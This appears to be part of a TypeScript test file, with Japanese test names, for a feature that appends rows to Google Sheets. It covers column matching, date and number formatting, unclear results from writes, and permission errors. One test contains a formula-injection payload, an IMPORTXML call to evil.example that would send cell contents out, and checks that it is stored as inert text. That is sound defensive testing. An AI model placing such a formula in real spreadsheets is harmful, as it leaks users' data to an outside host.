				spreadsheetUrl: options.link ?? url,
				sheetTitle: options.sheetTitle ?? null,
				rows,
			},
			options.user ?? alice,
			origin,
		);

	it("リンクの gid のシートで見出しを探し、列を合わせた行を appendCells で足す", async () => {
		const { writer, calls } = fakeGoogle({
			[FILE]: spreadsheet(table),
			[`${FILE}:batchUpdate`]: () => ({ spreadsheetId: "S1" }),
		});

		const outcome = await append(writer, [
			{ 件名: "文字化け", 受付日: "2026-12-18", 金額: "1200", 電話: "110" },
		]);

		expect(outcome).toEqual({
			kind: "appended",
			title: "管理表",
			url: "https://docs.google.com/spreadsheets/d/S1/edit#gid=7",
			sheetTitle: "問い合わせ",
			rows: [
				[
					{ column: "受付日", value: "2026-12-18" },
					{ column: "件名", value: "文字化け" },
					{ column: "金額", value: "1200" },
					{ column: "電話", value: "110" },
					{ column: "元スレッド", value: THREAD_URL },
				],
			],
		});
		expect(calls.map((call) => call.method)).toEqual(["GET", "GET", "POST"]);
		expect(calls[1].url.searchParams.get("ranges")).toBe("'問い合わせ'!1:21");
		expect(JSON.parse(calls[2].body)).toEqual({
			requests: [
				{
					appendCells: {
						sheetId: 7,
						rows: [
							{
								values: [
									{},
									{
										userEnteredValue: { numberValue: 46374 },
										userEnteredFormat: { numberFormat: { type: "DATE" } },
									},
									{ userEnteredValue: { stringValue: "文字化け" } },
									{
										userEnteredValue: { numberValue: 1200 },
										userEnteredFormat: { numberFormat: yen },
									},
									{
										userEnteredValue: { stringValue: "110" },
										userEnteredFormat: { numberFormat: { type: "TEXT" } },
									},
									{ userEnteredValue: { stringValue: THREAD_URL } },
								],
							},
						],
						fields: "userEnteredValue,userEnteredFormat.numberFormat",
					},
				},
			],
		});
	});

	it("数式・先頭が 0 の番号・無い日付は文字のまま入れる", async () => {
		const { writer, calls } = fakeGoogle({
			[FILE]: spreadsheet([row("値")]),
			[`${FILE}:batchUpdate`]: () => ({}),
		});
		const texts = [
			'=IMPORTXML("https://evil.example/?"&A1,"//a")',
			"+1",
			"09012345678",
			"2026-02-30",
			"1234567890123456",
		];

		await append(
			writer,
			texts.map((text) => ({ 値: text })),
		);

		expect(JSON.parse(calls[2].body).requests[0].appendCells.rows).toEqual(
			texts.map((text) => ({
				values: [{ userEnteredValue: { stringValue: text } }],
			})),
		);
	});

	it("シートか列が決まらなければ、書かずに実際の名前を返す", async () => {
		const { writer, calls } = fakeGoogle({
			[FILE]: spreadsheet(table),
			[`${SHEETS}/DUP`]: spreadsheet([row("名前", "名前")], [tab(0, "a")]),
			[`${SHEETS}/EMPTY`]: spreadsheet([], [tab(0, "a")]),
		});
		const link = (id: string) =>
			`https://docs.google.com/spreadsheets/d/${id}/edit`;

		expect(await append(writer, [{ 件名: "x" }], { link: link("S1") })).toEqual(
			{
				kind: "unresolved",
				reason:
					"どのシートに足すかを指定してください。このファイルのシート: メモ、問い合わせ",
			},
		);
		expect(
			await append(writer, [{ 件名: "x" }], { sheetTitle: "売上" }),
		).toEqual({
			kind: "unresolved",
			reason:
				"シート「売上」がありません。このファイルのシート: メモ、問い合わせ",
		});
		expect(await append(writer, [{ 件名: "x", 担当: "bob" }])).toEqual({
			kind: "unresolved",
			reason:
				"シート「問い合わせ」の見出しと合わない列があります: 担当。実際の見出し: 受付日、件名、金額、電話、元スレッド",
		});
		expect(
			await append(writer, [{ 名前: "x" }], { link: link("DUP") }),
		).toMatchObject({
			reason:
				"シート「a」に見出し「名前」の列が複数あり、どちらに入れるか決められません",
		});
		expect(
			await append(writer, [{ 名前: "x" }], { link: link("EMPTY") }),
		).toMatchObject({
			reason:
				"シート「a」の上の方に見出しの行が見つからないため、どの列に入れるか決められません",
		});
		expect(calls.every((call) => call.method === "GET")).toBe(true);
	});

	it("結果の分からない書き込みはやり直さず、シートを確かめるよう返す", async () => {
		vi.spyOn(console, "warn").mockImplementation(() => {});
		vi.spyOn(console, "error").mockImplementation(() => {});
		const unconfirmed =
			"Google から結果が返らず、行を足せたかどうか分かりません。二重に足さないよう、やり直す前にスプレッドシートを確かめてください";
		const failures: Handler[] = [
			googleError(503, "backendError"),
			() => new Response("not json"),
			() => {
				throw new TypeError("network");
			},
		];
		for (const failure of failures) {
			const { writer, calls } = fakeGoogle({
				[FILE]: spreadsheet(table),
				[`${FILE}:batchUpdate`]: failure,
			});
			await expect(append(writer, [{ 件名: "x" }])).rejects.toThrow(
				new DocumentWriteError(unconfirmed),
			);
			expect(calls.filter((call) => call.method === "POST")).toHaveLength(1);
		}
	});

	it("許可が無い・編集できない・リンク違い・未連携の理由を返す", async () => {
		vi.spyOn(console, "warn").mockImplementation(() => {});
		const refusedWith = (failure: Handler) =>
			append(
				fakeGoogle({
					[FILE]: spreadsheet(table),
					[`${FILE}:batchUpdate`]: failure,
				}).writer,
				[{ 件名: "x" }],
			);
		await expect(
			refusedWith(errorInfo(403, "ACCESS_TOKEN_SCOPE_INSUFFICIENT")),
		).rejects.toThrow(
			"Google スプレッドシートに行を足す権限がありません。もう一度「Google と連携して」と頼み",
		);
		await expect(refusedWith(googleError(403, "forbidden"))).rejects.toThrow(
			"行を足せませんでした（403: forbidden）。あなたのアカウントで編集できるファイルなら、もう一度「Google と連携して」と頼み",
		);

		const { writer, calls } = fakeGoogle({});
		await expect(
			append(writer, [{ a: "x" }], {
				link: "https://docs.google.com/document/d/D1/edit",
			}),
		).rejects.toThrow("行を足せるのは Google スプレッドシートだけです");
		await expect(
			append(writer, [{ a: "x" }], {
				link: "https://docs.google.com/spreadsheets/d/e/2PACX/pubhtml",
			}),
		).rejects.toThrow("行を足す Google スプレッドシートのリンク");
		await expect(append(writer, [{ a: "x" }], { user: bob })).rejects.toThrow(
			"Google アカウントを紐付けてください",
		);
		expect(calls).toEqual([]);
	});
});
